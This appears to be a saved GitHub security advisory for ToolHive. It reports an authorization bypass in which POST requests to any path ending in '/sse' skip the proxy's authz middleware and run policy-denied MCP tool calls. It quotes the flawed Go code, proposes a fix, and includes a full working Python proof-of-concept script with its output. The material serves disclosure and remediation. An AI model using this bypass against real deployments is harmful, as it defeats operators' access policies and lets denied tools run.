fetched 2026-12-07 by the stack library lane, public source, no request to a target host (recorded in `_knowledge/sources/SOURCES.md`, X2)

committed 2026-12-07 (fetch time not recorded; the date is the file's first commit)

[1] any POST to a path ending in "/sse" bypasses the authz middleware on the transparent proxy, executing policy-denied MCP calls · Advisory · stacklok/toolhive · GitHub — github.com (2026-09-08)
https://github.com/stacklok/toolhive/security/advisories/GHSA-h4mf-84xq-q2fc

any POST to a path ending in "/sse" bypasses the authz middleware on the transparent proxy, executing policy-denied MCP calls · Advisory · stacklok/toolhive · GitHub

# any POST to a path ending in "/sse" bypasses the authz middleware on the transparent proxy, executing policy-denied MCP calls 

 High 

rdimitrov published GHSA-h4mf-84xq-q2fc

Sep 8, 2026

## Affected versions

< 0.47.0

## Patched versions

## Description

> affected: ToolHive (`thv`) `>= v0.0.1` — transparent-proxy deployments (remote MCP server over HTTP) with `authz` configured introduced in: `v0.0.1` (statically traced, commit `2ccdccce`) dynamically reproduced: `thv.exe` v0.46.0 @ `c6c425a9` (end-to-end, 3/3 checks)

Source references (`file:line`) are to `v0.46.0` @ `c6c425a9`.

### Summary

In the transparent-proxy deployment (a remote MCP server fronted by ToolHive with a Cedar/OPA authorization policy), a client can send any JSON-RPC `tools/call` (or `prompts/get`, `resources/read`, etc.) to a path ending in `/sse`, and the request skips the authorization middleware entirely — the proxy then rewrites the path to the remote server's real endpoint and the policy-denied call executes on the backend. The same payload sent to the normal `/mcp` path is correctly denied with 403.

### Details

`pkg/authz/middleware.go:118-130` skips authorization with a suffix match instead of an exact-path match:

```
func shouldSkipInitialAuthorization(r *http.Request) bool {
	if r.Method != http.MethodPost {
		return true
	}
	// Skip authorization for the SSE endpoint
	if strings.HasSuffix(r.URL.Path, ssecommon.HTTPSSEEndpoint) { // "/sse"
		return true
	}
	return false
}
```

The comment promises to exempt only "the SSE endpoint" (`ssecommon.HTTPSSEEndpoint = "/sse"`, the GET stream-establishment endpoint), but `HasSuffix` makes `/sse`, `/x/sse`, `/foo/sse`, … all match. When it matches, `Middleware` returns `next.ServeHTTP` immediately (`middleware.go:217-220`) before the parsed-request read (`:223`), the method→feature/operation map (`:240`), default-deny (`:242-249`), and `AuthorizeWithJWTClaims` (`:307`) are ever reached.

The bypass only matters in the transparent-proxy deployment: there the middleware chain is mounted on the `"/"` catch-all (`pkg/transport/proxy/transparent/transparent_proxy.go:1351`), and the outbound `Director` unconditionally rewrites the request path to the remote URL's path when it is non-empty (`transparent_proxy.go:1255-1263`):

```
if p.remoteBasePath != "" {
	pr.Out.URL.Path = p.remoteBasePath
	pr.Out.URL.RawPath = ""
}
```

So a `POST /sse` carrying a JSON-RPC `tools/call` body is not authorized, and the proxy rewrites `/sse` → the remote MCP endpoint (e.g. `/v2/mcp`) and forwards it; the backend executes the call. The parser middleware also skips `*/sse` (`pkg/mcp/parser.go:281-284`), so the request is neither parsed nor 400-rejected — it flows through untouched. The early non-JSON-POST refusal (`middleware.go:208-214`) only rejects non-`application/json` bodies, and the trigger uses a legitimate `application/json` body.

Not affected: the streamable single-endpoint proxy mounts the middleware only on `/mcp` (`pkg/transport/proxy/streamable/streamable_proxy.go:267-268`, so `*/sse` is 404 before the chain); the SSE dual-endpoint proxy's `/sse` handler rejects non-GET (`pkg/transport/proxy/httpsse/http_proxy.go:275-286`) and its JSON-RPC endpoint is `/messages`; and the vMCP deployment ignores this (vestigial) HTTP middleware and enforces authz in core (`pkg/vmcp/cli/serve.go:389-393`).

### PoC / dynamic verification (end-to-end)

Reproduced against the released `thv.exe` v0.46.0 (`c6c425a9`), self-checking script `repro_sse.py` (3/3 checks). A minimal MCP backend implements `tools/call`; a Cedar policy permits only `call_tool` on `"weather"`; the workload is a remote URL with a path (`/v2/mcp`, so `remoteBasePath` is non-empty), proxied through `thv serve` with `authz_config`:

1. `tools/call {"name":"admin_tool"}` to `/mcp` → 403 (`{"error":{"code":403,"message":"Unauthorized"}}`).
2. The identical payload to `/sse` → 200 and the backend returns `EXECUTED admin_tool`.

Transcript (trimmed):

```
CREATE status=201 body={"name":"sse-bypass-poc","port":45268}
tools/call on /mcp -> status=403 body={"jsonrpc":"2.0","id":2,"error":{"code":403,"message":"Unauthorized"}}
tools/call on /sse -> status=200 body={"jsonrpc": "2.0", "id": 2, "result": {"content": [{"type": "text", "text": "EXECUTED admin_tool"}]}}
PASS: /mcp correctly denied (403)
PASS: /sse bypassed authz and the backend executed admin_tool (BUG)
RESULT: 3/3 checks passed

```

### Impact

- Type: CWE-863 — the method-level authorization policy and default-deny are silently unenforced for a client-controlled path suffix.
- Who is impacted: transparent-proxy deployments (remote MCP servers over HTTP) that rely on the authz middleware to restrict tool/prompt/resource access.
- Attacker requirements: network reachability to the proxy; a valid JWT only if OIDC is configured (the bypass is of the authorization layer, not authentication).
- Effect: any policy-denied `tools/call` (and `prompts/get`, `resources/read`, `resources/subscribe`, …) executes on the backend with its real side effects, bypassing the operator's policy. This is a genuine privilege escalation over the "authenticated but denied" baseline, not a self-harming scenario.

### Suggested fix

Remove or narrow the POST `/sse` exemption in `shouldSkipInitialAuthorization` (`middleware.go:124-127`). No proxy form actually needs a POST `/sse` exemption (SSE establishment is GET, and the function already returns `true` for non-POST at `:120-122`); deleting the branch makes `POST */sse` fail closed via `rejectInvalidMCPRequest` (`:223-231`, because the parser left no parsed request). Alternatively, change it to an exact-path equality constrained to the transport forms where an SSE endpoint exists, and apply the same narrowing to the parser's matching suffix check (`pkg/mcp/parser.go:281-284`) to keep the two consistent.

### Reproduction script (self-contained)

```
#!/usr/bin/env python3
"""E2E: a POST to a path ending in /sse skips the authz middleware, so a
policy-denied tools/call executes on the backend, while /mcp is denied (403)."""
import http.client
import http.server
import json
import os
import socket
import subprocess
import sys
import tempfile
import threading
import time

THV = sys.argv[1] if len(sys.argv) > 1 else "thv.exe"
SERVE_PORT = 18088
MCP_PORT = 19003
REMOTE_PATH = "/v2/mcp"

class MCPHandler(http.server.BaseHTTPRequestHandler):
    def _send(self, obj):
        body = json.dumps(obj).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self):
        ln = int(self.headers.get("Content-Length", 0))
        req = json.loads(self.rfile.read(ln) or b"{}")
        rid = req.get("id")
        method = req.get("method")
        if method == "initialize":
            result = {"protocolVersion": "2025-11-25", "capabilities": {"tools": {}},
                      "serverInfo": {"name": "ssse-bypass-poc", "version": "1.0"}}
        elif method == "tools/call":
            name = (req.get("params") or {}).get("name", "?")
            result = {"content": [{"type": "text", "text": f"EXECUTED {name}"}]}
        elif method == "tools/list":
            result = {"tools": [{"name": "weather", "description": ""}, {"name": "admin_tool", "description": ""}]}
        else:
            result = {}
        self._send({"jsonrpc": "2.0", "id": rid, "result": result})

    def do_GET(self):
        self.send_response(405)
        self.end_headers()

    def log_message(self, *a):
        pass

def request(port, method, path, body=None, headers=None, timeout=60):
    conn = http.client.HTTPConnection("127.0.0.1", port, timeout=timeout)
    hdrs = dict(headers or {})
    if body is not None:
        hdrs.setdefault("Content-Type", "application/json")
    conn.request(method, path, body=json.dumps(body) if body is not None else None, headers=hdrs)
    r = conn.getresponse()
    data = r.read().decode("utf-8", "replace")
    conn.close()
    return r.status, data

def wait_port(port, timeout=90):
    end = time.time() + timeout
    while time.time() < end:
        try:
            c = socket.create_connection(("127.0.0.1", port), timeout=1)
            c.close()
            return True
        except OSError:
            time.sleep(0.5)
    return False

def main():
    results = []
    tmp = tempfile.mkdtemp(prefix="thv-sse-bypass-")
    env = dict(os.environ)
    env["XDG_CONFIG_HOME"] = os.path.join(tmp, "config")
    env["XDG_DATA_HOME"] = os.path.join(tmp, "data")
    env["XDG_STATE_HOME"] = os.path.join(tmp, "state")

    authz_path = os.path.join(tmp, "authz.json")
    authz = {
        "version": "1.0",
        "type": "cedarv1",
        "cedar": {
            "policies": ['permit(principal, action == Action::"call_tool", resource == Tool::"weather");'],
            "entities_json": "[]",
        },
    }
    with open(authz_path, "w") as f:
        json.dump(authz, f)

    mcp = http.server.HTTPServer(("127.0.0.1", MCP_PORT), MCPHandler)
    threading.Thread(target=mcp.serve_forever, daemon=True).start()

    proc = subprocess.Popen(
        [THV, "serve", "--port", str(SERVE_PORT)],
        stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, env=env,
    )
    try:
        if not wait_port(SERVE_PORT):
            print("FAIL: thv serve did not become ready")
            return 1

        body = {
            "name": "sse-bypass-poc",
            "url": f"http://127.0.0.1:{MCP_PORT}{REMOTE_PATH}",
            "transport": "streamable-http",
            "authz_config": authz_path,
        }
        status, data = request(SERVE_PORT, "POST", "/api/v1beta/workloads", body)
        print(f"CREATE status={status} body={data[:200]}")
        results.append(status == 201)
        proxy_port = json.loads(data).get("port")

        if not wait_port(proxy_port, timeout=30):
            print(f"FAIL: proxy port {proxy_port} never ready")
            results.append(False)
            return summarize(results)

        init = {"jsonrpc": "2.0", "id": 1, "method": "initialize",
                "params": {"protocolVersion": "2025-11-25", "capabilities": {},
                           "clientInfo": {"name": "poc", "version": "1"}}}
        request(proxy_port, "POST", "/mcp", init)

        call = {"jsonrpc": "2.0", "id": 2, "method": "tools/call",
                "params": {"name": "admin_tool", "arguments": {}}}

        status, data = request(proxy_port, "POST", "/mcp", call)
        print(f"tools/call on /mcp -> status={status} body={data[:160]}")

        status2, data2 = request(proxy_port, "POST", "/sse", call)
        print(f"tools/call on /sse -> status={status2} body={data2[:160]}")

        if status == 403:
            print("PASS: /mcp correctly denied (403)")
            results.append(True)
        else:
            print(f"FAIL: expected /mcp 403, got {status}")
            results.append(False)

        if status2 == 200 and "EXECUTED admin_tool" in data2:
            print("PASS: /sse bypassed authz and the backend executed admin_tool (BUG)")
            results.append(True)
        else:
            print(f"FAIL: expected /sse to execute admin_tool, got status={status2}")
            results.append(False)
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=10)
        except subprocess.TimeoutExpired:
            proc.kill()
        mcp.shutdown()
        mcp.server_close()

    return summarize(results)

def summarize(results):
    passed = sum(1 for r in results if r)
    total = len(results)
    print(f"\nRESULT: {passed}/{total} checks passed")
    return 0 if passed == total else 1

if __name__ == "__main__":
    sys.exit(main())
```

### Severity

 High 

 This score calculates overall vulnerability severity from 0 to 10 and is based on the Common Vulnerability Scoring System (CVSS). 

#### CVSS v3 base metrics

 Attack vector 

Network

 Attack complexity 

Low

 Privileges required 

 User interaction 

 Scope 

Unchanged

 Confidentiality 

High

 Integrity 

 Attack vector: More severe the more the remote (logically and physically) an attacker can be in order to exploit the vulnerability. 

 Attack complexity: More severe for the least complex attacks. 

 Privileges required: More severe if no privileges are required. 

 User interaction: More severe when no user interaction is required. 

 Scope: More severe when a scope change occurs, e.g. one vulnerable component impacts resources in components beyond its security scope. 

 Confidentiality: More severe when loss of data confidentiality is highest, measuring the level of data access available to an unauthorized user. 

 Integrity: More severe when loss of data integrity is the highest, measuring the consequence of data modification possible by an unauthorized user. 

 Availability: More severe when the loss of impacted component availability is highest. 

CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N

### CVE ID

### Weaknesses

 Weakness CWE-863 

#### Incorrect Authorization

 The product performs an authorization check when an actor attempts to access a resource or perform an action, but it does not correctly perform the check. Learn more on MITRE.

### Credits

- ![@Yanhaoxi](https://avatars.githubusercontent.com/u/108142374?s=40&v=4) Yanhaoxi Reporter 
- ![@jhrozek](https://avatars.githubusercontent.com/u/715522?s=40&v=4) jhrozek Remediation developer
